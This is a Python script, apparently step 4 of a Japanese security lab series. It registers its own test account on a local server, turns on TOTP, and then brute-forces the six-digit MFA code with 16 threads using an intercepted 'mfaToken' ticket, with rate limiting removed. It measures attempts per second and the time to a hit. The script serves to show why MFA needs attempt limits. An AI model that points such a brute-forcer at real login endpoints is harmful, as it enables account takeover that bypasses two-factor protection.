"""ステップ4: 回数の制限を外して、盗んだ切符で 6 桁を総当たりする（手元の自分のアカウントだけ）。
1 回の推測で当たる確率は 3 / 10^6（±1 窓の 3 つのコード）。何回で当たるか、1 秒に何回送れるかを測る。
使い方: python3 step4-brute.py 秒数"""
import http.client, json, random, sys, threading, time
from lib import *

PW = "the lantern keeper counts nine stars"
limit = float(sys.argv[1])
name = "brute" + str(int(time.time()))[-6:]
s, tok = register(name, PW)
_, setup, _ = call("POST", "/me/totp", {"password": PW}, token=tok["accessToken"])
call("POST", "/me/totp/confirm", {"code": totp(setup["secret"])}, token=tok["accessToken"])
wait_next_window()

state = {"ticket": None, "tries": 0, "hit": None, "codes": {}, "stop": False}
lock = threading.Lock()

def new_ticket():
    s, ch, _ = call("POST", "/tokens", {"name": name, "password": PW})
    return ch["mfaToken"]

def worker():
    c = http.client.HTTPConnection("127.0.0.1", 8101)
    rnd = random.Random()
    while not state["stop"]:
        code = "%06d" % rnd.randrange(1_000_000)
        c.request("POST", "/tokens/mfa", json.dumps({"mfaToken": state["ticket"], "code": code}), {"Content-Type": "application/json"})
        r = c.getresponse(); r.read()
        with lock:
            state["tries"] += 1
            state["codes"][r.status] = state["codes"].get(r.status, 0) + 1
            if r.status == 200 and not state["hit"]:
                state["hit"] = (state["tries"], time.time() - t0, code)
                state["stop"] = True

state["ticket"] = new_ticket()
t0 = time.time()
ths = [threading.Thread(target=worker) for _ in range(16)]
[t.start() for t in ths]
last_ticket = t0
while not state["stop"] and time.time() - t0 < limit:
    time.sleep(1)
    if time.time() - last_ticket > 240:  # 切符は 5 分で切れるので、パスワードで取り直す
        state["ticket"] = new_ticket(); last_ticket = time.time()
state["stop"] = True
[t.join() for t in ths]
el = time.time() - t0
print(f"{el:.0f} 秒で {state['tries']} 回（{state['tries']/el:.0f} 回/秒）。応答: {state['codes']}")
if state["hit"]:
    print(f"当たり: {state['hit'][0]} 回目、{state['hit'][1]:.0f} 秒、コード {state['hit'][2]}")
else:
    print("当たらず")
rate = state["tries"] / el
print(f"1 回あたり 3/10^6 → 期待は 約 {1e6/3:,.0f} 回 = {1e6/3/rate/60:.1f} 分")
